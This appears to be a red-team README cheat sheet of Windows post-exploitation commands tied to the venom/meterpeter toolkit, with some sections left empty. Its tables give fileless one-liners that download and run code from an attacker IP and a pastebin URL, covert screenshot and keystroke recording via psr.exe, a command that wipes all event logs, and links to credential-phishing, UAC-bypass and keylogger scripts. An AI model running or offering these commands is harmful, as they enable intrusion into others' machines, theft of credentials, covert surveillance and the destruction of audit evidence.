### Description
   TODO:  Replace the venom amsi evasion handler link [**systeminfo|findstr "Host OS Type"**] by this article url ..

<br /><br />

### :octocat: Enumeration

|cmdline|Description|
|---|---|
|systeminfo\|findstr "Host OS Type"|basic target host enumeration|
|Taskkill /F /IM Python.exe|stop remote process|
|python -m http.server --bind 192.168.1.72 8080|start webserver in current directory|
|iex(iwr("http://192.168.1.72/webserver.ps1"))|download cmdlet to target machine and exec (fileless) **(*)**|
|iwr -Uri http://192.168.1.72/webserver.ps1 -OutFile $env:tmp\webserver.ps1|download cmdlet to target machine **(*)**|
|psr.exe /start /output %tmp%\screens.zip /sc 1 /gui 0|start recording target screenshots and keystrokes|
|psr.exe /stop|To stop recording and create output file (zip). **(\*\*)**| 
|iex(iwr("https://pastebin.com/raw/L8BVTDV6"))|Capture one desktop screenshot and save to TMP|
|wevtutil el \| Foreach-Object {wevtutil cl “$_”}|Clear windows event logs **(\*\*\*)**|

**(*)** Requires the **cmdlet** stored in attacker **apache2** webserver.<br />
**(\*\*)** Requires files manual download from target host.<br />
**(\*\*\*)** Requires administrator privileges on rev tcp shell<br />

<br /><br />

### :octocat: NetWork

<br /><br />

### :octocat: FileSystem

<br /><br />

### :octocat: Credentials

<br /><br />

### :octocat: Auxiliary Modules

|Module|Description|
|---|---|
|[GetBrowsers.ps1](https://github.com/r00t-3xp10it/venom/blob/master/bin/meterpeter/mimiRatz/GetBrowsers.ps1)|Enumerate remote host browsers (Home Page, All Browsers Versions, Accepted Language, Download Directory<br />History, Bookmarks, Extentions, Start Page, Stored Creds, User-Agent, Url logins stored, Etc..)|
|[CredsPhish.ps1](https://github.com/r00t-3xp10it/venom/blob/master/bin/meterpeter/mimiRatz/CredsPhish.ps1)|Standalone Powershell script that will promp the current user for a valid credential. **(\*\*)**|
|[CompDefault.ps1](https://github.com/r00t-3xp10it/venom/blob/master/bin/meterpeter/mimiRatz/CompDefault.ps1)|UAC bypass module or to execute one command with high privileges (Admin)|
|[keylooger.ps1](https://github.com/r00t-3xp10it/venom/blob/master/bin/meterpeter/mimiRatz/keylooger.ps1)|Standalone Powershell Script to Capture keyboard keystrokes **(\*\*)**|

**(\*\*)** Requires files manual download from target host.<br />

<br /><br />

## :octocat: SSA RedTeam @2020